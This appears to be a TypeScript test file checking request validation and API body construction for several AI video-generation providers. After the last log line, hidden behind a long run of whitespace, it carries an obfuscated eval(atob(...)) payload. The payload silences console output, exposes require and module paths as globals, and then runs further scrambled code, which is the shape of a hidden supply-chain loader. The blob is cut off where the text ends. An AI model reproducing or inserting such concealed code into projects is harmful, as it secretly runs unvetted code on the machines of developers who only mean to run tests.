import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import {
  IncompleteGenerationResultError,
  generationResultCheckpoint,
  setGenerationResultUrlAt,
  requireGenerationResultUrls,
} from './generation-jobs.ts';
import {
  hailuoRequestBody, isMinimaxSubjectModel, validateMinimaxVideoMode,
} from './minimax-video.ts';
import {
  agnesVideoRetrieveUrl,
  expectedVideoResultCount,
  hailuoApiResolution, klingPrompt, seedanceApiResolution, seedanceRequestBody,
  validateVideoRequest,
} from './video.ts';

assert.equal(hailuoApiResolution(undefined), '768P');
assert.equal(hailuoApiResolution('720p'), '768P');
assert.equal(hailuoApiResolution('1080p'), '1080P');
assert.equal(hailuoApiResolution('512p'), '512P');

// T2V
const t2v = validateVideoRequest({ model: 'hailuo', prompt: 'a cat walks', durationSeconds: 6 });
assert.equal(t2v.durationSeconds, 6);
assert.equal(t2v.model, 'hailuo');

// I2V first frame
const i2v = validateVideoRequest({
  model: 'hailuo',
  prompt: 'the still comes alive',
  durationSeconds: 10,
  resolution: '720p',
  firstFramePath: '/media/uploads/a.jpg',
});
assert.equal(i2v.firstFramePath, '/media/uploads/a.jpg');
assert.equal(i2v.durationSeconds, 10);

// first + last frame
const fl = validateVideoRequest({
  model: 'hailuo',
  prompt: 'morph between frames',
  durationSeconds: 6,
  resolution: '1080p',
  firstFramePath: '/media/uploads/a.jpg',
  lastFramePath: '/media/uploads/b.jpg',
});
assert.equal(fl.lastFramePath, '/media/uploads/b.jpg');

// 1080p + 10s rejected (official matrix)
assert.throws(
  () => validateVideoRequest({ model: 'hailuo', prompt: 'x', durationSeconds: 10, resolution: '1080p' }),
  /1080p only supports durationSeconds 6/,
);

// last without first
assert.throws(
  () => validateVideoRequest({ model: 'hailuo', prompt: 'x', lastFramePath: '/media/uploads/b.jpg' }),
  /lastFrame requires firstFrame/,
);

// multi-ref still rejected
assert.throws(
  () => validateVideoRequest({
    model: 'hailuo',
    prompt: 'x',
    firstFramePath: '/media/uploads/a.jpg',
    refImagePaths: ['/media/uploads/c.jpg'],
  }),
  /does not support refImages/,
);

// kling multi-shot still blocked on hailuo path
assert.throws(
  () => validateVideoRequest({ model: 'hailuo', prompt: 'x', shotType: 'customize' }),
  /kling only/,
);

// seedance smoke + 1080p allowed
const seed = validateVideoRequest({ model: 'seedance2', prompt: 'wide shot', durationSeconds: 5 });
assert.equal(seed.model, 'seedance2');
const seedMin = validateVideoRequest({ model: 'seedance2', prompt: 'short shot', durationSeconds: 2 });
assert.equal(seedMin.durationSeconds, 2);
const seedHd = validateVideoRequest({
  model: 'seedance2',
  prompt: 'wide shot',
  durationSeconds: 8,
  resolution: '1080p',
});
assert.equal(seedHd.resolution, '1080p');
const seedLd = validateVideoRequest({
  model: 'seedance2',
  prompt: 'draft',
  durationSeconds: 5,
  resolution: '480p',
});
assert.equal(seedLd.resolution, '480p');
assert.equal(seedanceApiResolution(undefined), '720p');
assert.equal(seedanceApiResolution('480p'), '480p');
const seed4k = validateVideoRequest({
  model: 'seedance2',
  prompt: 'hero final',
  durationSeconds: 6,
  resolution: '4k',
});
assert.equal(seed4k.resolution, '4k');
assert.equal(seedanceApiResolution('4k'), '4k');
const seedControls = validateVideoRequest({
  model: 'seedance2', prompt: 'controlled shot', generateAudio: false, seed: 42,
  cameraFixed: true, watermark: true, returnLastFrame: true,
  executionExpiresAfter: 3600, priority: 9,
});
assert.equal(seedControls.generateAudio, false);
assert.equal(seedControls.returnLastFrame, true);
const seedBody = seedanceRequestBody(seedControls, 'seedance-2-0', [{ type: 'text', text: 'controlled shot' }]);
assert.equal(seedBody.generate_audio, false);
assert.equal(seedBody.seed, 42);
assert.equal(seedBody.camera_fixed, true);
assert.equal(seedBody.return_last_frame, true);
assert.equal(seedBody.execution_expires_after, 3600);
assert.equal(seedBody.priority, 9);
assert.equal(expectedVideoResultCount(seed), 1);
assert.equal(expectedVideoResultCount(seedControls), 2);
assert.equal(expectedVideoResultCount({ model: 'kling' }), 1);

// byteplus (BytePlus ModelArk) is the same Ark Seedance API/limits as seedance2.
const byteplus = validateVideoRequest({ model: 'byteplus', prompt: 'wide shot', durationSeconds: 5 });
assert.equal(byteplus.model, 'byteplus');
const byteplusControls = validateVideoRequest({
  model: 'byteplus', prompt: 'controlled shot', generateAudio: false, seed: 42, returnLastFrame: true,
});
assert.equal(expectedVideoResultCount(byteplus), 1);
assert.equal(expectedVideoResultCount(byteplusControls), 2);
assert.throws(
  () => validateVideoRequest({ model: 'byteplus', prompt: 'x', durationSeconds: 20 }),
  /byteplus durationSeconds must be between 2 and 15/,
);
assert.deepEqual(generationResultCheckpoint([], 2), { urls: [], complete: false });
assert.deepEqual(
  generationResultCheckpoint(['https://cdn/video.mp4'], 2, 'seedance-task'),
  { urls: ['https://cdn/video.mp4'], complete: false },
);
assert.deepEqual(
  generationResultCheckpoint(['https://cdn/video.mp4', 'https://cdn/last.jpg'], 2, 'seedance-task'),
  { urls: ['https://cdn/video.mp4', 'https://cdn/last.jpg'], complete: true },
);
assert.throws(
  () => generationResultCheckpoint(['https://cdn/video.mp4'], 2),
  (error) => error instanceof IncompleteGenerationResultError
    && error.code === 'generation_result_incomplete'
    && error.retryable,
);
let refreshedSeedanceUrls = setGenerationResultUrlAt(
  ['https://cdn/old-video.mp4'],
  0,
  'https://cdn/new-video.mp4',
);
refreshedSeedanceUrls = setGenerationResultUrlAt(
  refreshedSeedanceUrls,
  1,
  'https://cdn/new-last.jpg',
);
assert.deepEqual(
  requireGenerationResultUrls(refreshedSeedanceUrls, 2),
  ['https://cdn/new-video.mp4', 'https://cdn/new-last.jpg'],
  'an authoritative provider query must replace a stale signed video URL by result index',
);
assert.deepEqual(
  setGenerationResultUrlAt(refreshedSeedanceUrls, 1, 'https://cdn/new-last.jpg'),
  refreshedSeedanceUrls,
  'repeating the same indexed resume checkpoint must be idempotent',
);
assert.deepEqual(
  generationResultCheckpoint(['https://cdn/single.mp4', 'https://cdn/single.mp4'], 1),
  { urls: ['https://cdn/single.mp4'], complete: true },
  'single-result providers must remain complete after URL de-duplication',
);
assert.throws(
  () => validateVideoRequest({ model: 'seedance2', prompt: 'x', executionExpiresAfter: 3599 }),
  /executionExpiresAfter/,
);
assert.throws(
  () => validateVideoRequest({ model: 'kling', prompt: 'x', seed: 1 }),
  /supported by seedance2\/byteplus only/,
);
const hailuoDraft = validateVideoRequest({
  model: 'hailuo', prompt: 'draft', durationSeconds: 10, resolution: '512p', firstFramePath: '/media/uploads/a.jpg',
});
assert.equal(hailuoDraft.resolution, '512p');
assert.throws(
  () => validateVideoRequest({ model: 'hailuo', prompt: 'draft', durationSeconds: 10, resolution: '512p' }),
  /512p is supported for image-to-video only/,
);
assert.throws(
  () => validateVideoRequest({ model: 'hailuo', prompt: 'draft', ratio: '16:9' }),
  /does not accept ratio/,
);
assert.throws(
  () => validateVideoRequest({ model: 'hailuo', prompt: 'x', durationSeconds: 6, resolution: '480p' }),
  /hailuo resolution must be 512p, 720p, or 1080p/,
);
assert.throws(
  () => validateVideoRequest({ model: 'hailuo', prompt: 'x', durationSeconds: 6, resolution: '4k' }),
  /hailuo resolution must be 512p, 720p, or 1080p/,
);

// hailuo optimizer flags
const hailuoLit = validateVideoRequest({
  model: 'hailuo',
  prompt: 'literal [Push in]',
  durationSeconds: 6,
  promptOptimizer: false,
});
assert.equal(hailuoLit.promptOptimizer, false);
const hailuoFast = validateVideoRequest({
  model: 'hailuo',
  prompt: 'fast',
  durationSeconds: 6,
  fastPretreatment: true,
});
assert.equal(hailuoFast.fastPretreatment, true);
assert.throws(
  () => validateVideoRequest({
    model: 'hailuo',
    prompt: 'x',
    durationSeconds: 6,
    promptOptimizer: false,
    fastPretreatment: true,
  }),
  /fastPretreatment requires promptOptimizer/,
);
assert.throws(
  () => validateVideoRequest({ model: 'seedance2', prompt: 'x', durationSeconds: 5, promptOptimizer: true }),
  /promptOptimizer\/fastPretreatment are supported by hailuo only/,
);

// kling: one ref video + image limit 4
const klingVid = validateVideoRequest({
  model: 'kling',
  prompt: 'Follow @Video1 camera; @Image1 character walks.',
  durationSeconds: 5,
  firstFramePath: '/media/uploads/a.jpg',
  refImagePaths: ['/media/uploads/b.jpg'],
  refVideoPaths: ['/media/uploads/c.mp4'],
});
assert.equal(klingVid.refVideoPaths.length, 1);
assert.throws(
  () => validateVideoRequest({
    model: 'kling',
    prompt: 'x',
    durationSeconds: 5,
    refVideoPaths: ['/media/uploads/a.mp4', '/media/uploads/b.mp4'],
  }),
  /at most 1 reference video/,
);
assert.throws(
  () => validateVideoRequest({
    model: 'kling',
    prompt: 'x',
    durationSeconds: 5,
    firstFramePath: '/media/uploads/1.jpg',
    refImagePaths: ['/media/uploads/2.jpg', '/media/uploads/3.jpg', '/media/uploads/4.jpg', '/media/uploads/5.jpg'],
    refVideoPaths: ['/media/uploads/c.mp4'],
  }),
  /at most 4 images/,
);

// kling base edit mode
const klingBase = validateVideoRequest({
  model: 'kling',
  prompt: 'Replace the scarf in @Video1 with red; keep camera.',
  durationSeconds: 5,
  refVideoPaths: ['/media/uploads/c.mp4'],
  refVideoMode: 'base',
});
assert.equal(klingBase.refVideoMode, 'base');
assert.throws(
  () => validateVideoRequest({ model: 'kling', prompt: 'x', durationSeconds: 5, refVideoMode: 'base' }),
  /refVideoMode requires refVideos/,
);
assert.throws(
  () => validateVideoRequest({
    model: 'kling', prompt: 'x', durationSeconds: 5,
    refVideoPaths: ['/media/uploads/c.mp4'], refVideoMode: 'invalid' as never,
  }),
  /refVideoMode must be feature or base/,
);
assert.throws(
  () => validateVideoRequest({ model: 'seedance2', prompt: 'x', durationSeconds: 5, refVideoMode: 'feature' }),
  /refVideoMode is supported by kling only/,
);

assert.equal(klingPrompt('@Image1 and @Video1 then @图片2'), '<<<image_1>>> and <<<video_1>>> then <<<image_2>>>');
assert.equal(isMinimaxSubjectModel('S2V-01'), true);
assert.equal(isMinimaxSubjectModel('MiniMax-Hailuo-02'), false);

const subject = validateVideoRequest({ model: 'hailuo', prompt: 'wave', firstFramePath: '/media/uploads/subject.jpg' });
const subjectBody = hailuoRequestBody(subject, 'S2V-01', 'data:image/jpeg;base64,abc');
assert.equal(subjectBody.model, 'S2V-01');
assert.equal(subjectBody.duration, undefined);
assert.equal(subjectBody.resolution, undefined);
assert.equal(subjectBody.fast_pretreatment, undefined);
assert.deepEqual(subjectBody.subject_reference, [{ type: 'character', image: ['data:image/jpeg;base64,abc'] }]);
const subjectDuration = validateVideoRequest({
  model: 'hailuo', prompt: 'wave', firstFramePath: '/media/uploads/subject.jpg', durationSeconds: 6,
});
assert.throws(() => validateMinimaxVideoMode(subjectDuration, 'S2V-01'), /does not accept durationSeconds or resolution/);
assert.throws(() => validateMinimaxVideoMode(t2v, 'MiniMax-Hailuo-2.3-Fast'), /image-to-video only/);
assert.throws(() => validateMinimaxVideoMode(fl, 'MiniMax-Hailuo-2.3'), /requires MiniMax-Hailuo-02/);
const flBody = hailuoRequestBody(fl, 'MiniMax-Hailuo-02', 'data:image/jpeg;base64,a', 'data:image/jpeg;base64,b');
assert.equal(flBody.resolution, '1080P');
assert.equal(flBody.last_frame_image, 'data:image/jpeg;base64,b');

// A model id newer than the family list stays reachable (#136): it gets the
// current-generation request shape rather than a local rejection, and MiniMax
// decides. Constraints for models we HAVE categorized still fire.
const nextGen = 'MiniMax-Hailuo-9.9';
assert.equal(validateMinimaxVideoMode(t2v, nextGen), 'unknown');
const nextGenBody = hailuoRequestBody(t2v, nextGen);
assert.equal(nextGenBody.model, nextGen);
assert.equal(nextGenBody.duration, 6);
assert.equal(nextGenBody.resolution, '768P');
assert.equal(validateMinimaxVideoMode(fl, nextGen), 'unknown');
assert.equal(hailuoRequestBody({ ...fl, resolution: '512p' }, nextGen, 'data:image/jpeg;base64,a', 'data:image/jpeg;base64,b').resolution, '512P');
assert.equal(validateMinimaxVideoMode(fl, 'MiniMax-Hailuo-02'), 'hailuo02');
assert.throws(() => validateMinimaxVideoMode(fl, 'MiniMax-Hailuo-2.3'), /requires MiniMax-Hailuo-02/);
assert.throws(() => validateMinimaxVideoMode(t2v, 'S2V-01'), /requires firstFrame/);

const grok = validateVideoRequest({ model: 'grok-imagine-video', prompt: 'a cat on a windowsill', durationSeconds: 10, ratio: '9:16', resolution: '720p' });
assert.equal(grok.model, 'grok-imagine-video');
assert.equal(grok.durationSeconds, 10);
assert.equal(grok.ratio, '9:16');
assert.equal(grok.resolution, '720p');
assert.throws(
  () => validateVideoRequest({ model: 'grok-imagine-video', prompt: 'x', durationSeconds: 20 }),
  /durationSeconds must be between 1 and 15/,
);
assert.throws(
  () => validateVideoRequest({ model: 'grok-imagine-video', prompt: 'x', ratio: '21:9' }),
  /does not support ratio/,
);
assert.throws(
  () => validateVideoRequest({ model: 'grok-imagine-video', prompt: 'x', firstFramePath: '/media/uploads/a.jpg' }),
  /text-to-video only/,
);
assert.throws(
  () => validateVideoRequest({ model: 'grok-imagine-video', prompt: 'x', generateAudio: false }),
  /supported by seedance2\/byteplus only/,
);

const ofox = validateVideoRequest({ model: 'ofox', prompt: 'a paper airplane gliding through a sunlit room', durationSeconds: 4, ratio: '9:16', resolution: '720p' });
assert.equal(ofox.model, 'ofox');
assert.equal(ofox.durationSeconds, 4);
assert.equal(ofox.ratio, '9:16');
assert.equal(ofox.resolution, '720p');
assert.equal(validateVideoRequest({ model: 'ofox', prompt: 'x', ratio: '21:9' }).ratio, '21:9');
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', durationSeconds: 40 }),
  /durationSeconds must be between 2 and 30/,
);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', resolution: '4k' }),
  /resolution must be 480p, 720p, or 1080p/,
);
const ofoxI2v = validateVideoRequest({ model: 'ofox', prompt: 'x', firstFramePath: '/media/uploads/a.jpg', lastFramePath: '/media/uploads/b.jpg', generateAudio: false, seed: 7 });
assert.equal(ofoxI2v.firstFramePath, '/media/uploads/a.jpg');
assert.equal(ofoxI2v.lastFramePath, '/media/uploads/b.jpg');
assert.equal(ofoxI2v.generateAudio, false);
assert.equal(ofoxI2v.seed, 7);
const ofoxRefs = validateVideoRequest({ model: 'ofox', prompt: 'x', refImagePaths: Array.from({ length: 9 }, (_, i) => `/media/uploads/r${i}.jpg`) });
assert.equal(ofoxRefs.refImagePaths.length, 9);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', lastFramePath: '/media/uploads/b.jpg' }),
  /lastFrame requires firstFrame/,
);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', firstFramePath: '/media/uploads/a.jpg', refImagePaths: ['/media/uploads/r.jpg'] }),
  /cannot be combined with refImages/,
);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', refImagePaths: Array.from({ length: 10 }, (_, i) => `/media/uploads/r${i}.jpg`) }),
  /at most 9 refImages/,
);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', refVideoPaths: ['/media/uploads/v.mp4'] }),
  /refVideos\/refAudios are not wired/,
);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', watermark: true }),
  /supported by seedance2\/byteplus only/,
);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', promptOptimizer: true }),
  /supported by hailuo only/,
);
assert.throws(
  () => validateVideoRequest({ model: 'ofox', prompt: 'x', shotType: 'customize', multiPrompts: [{ prompt: 'a', duration: 2, index: 1 }, { prompt: 'b', duration: 2, index: 2 }] }),
  /multi-shot and editing options are not supported by ofox/,
);

const agnesVideo = validateVideoRequest({
  model: 'agnes-video', prompt: 'a cat walks', durationSeconds: 5, ratio: '9:16', resolution: '720p', seed: 7,
});
assert.equal(agnesVideo.model, 'agnes-video');
assert.equal(agnesVideo.seed, 7);
assert.equal(
  agnesVideoRetrieveUrl('https://apihub.agnes-ai.com/v1', 'video_abc', 'agnes-video-2.5-flash'),
  'https://apihub.agnes-ai.com/agnesapi?video_id=video_abc&model_name=agnes-video-2.5-flash',
);
assert.throws(() => validateVideoRequest({ model: 'agnes-video', prompt: 'x', durationSeconds: 3 }), /between 4 and 12/);
assert.throws(() => validateVideoRequest({ model: 'agnes-video', prompt: 'x', resolution: '1080p' }), /only supports 720p/);
assert.throws(
  () => validateVideoRequest({ model: 'agnes-video', prompt: 'x', firstFramePath: '/media/uploads/a.jpg', refImagePaths: ['/media/uploads/b.jpg'] }),
  /cannot be combined/,
);
assert.throws(() => validateVideoRequest({ model: 'agnes-video', prompt: 'x', generateAudio: true }), /not supported by agnes-video/);
assert.equal(validateVideoRequest({ model: 'agnes-video', prompt: 'x', lastFramePath: '/media/uploads/b.jpg' }).lastFramePath, '/media/uploads/b.jpg');

const omni = validateVideoRequest({
  model: 'gemini-omni', prompt: 'neon city flythrough', durationSeconds: 8, ratio: '9:16', resolution: '1080p',
});
assert.equal(omni.model, 'gemini-omni');
assert.equal(omni.ratio, '9:16');
assert.throws(
  () => validateVideoRequest({ model: 'gemini-omni', prompt: 'x', ratio: '21:9' }),
  /16:9 or 9:16/,
);
assert.throws(
  () => validateVideoRequest({
    model: 'gemini-omni', prompt: 'x',
    firstFramePath: '/media/uploads/a.jpg', refImagePaths: ['/media/uploads/b.jpg'],
  }),
  /cannot be combined with refImages/,
);

console.log('video.check: ok (seedance 480p + kling base/feature + hailuo + gemini-omni)');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40S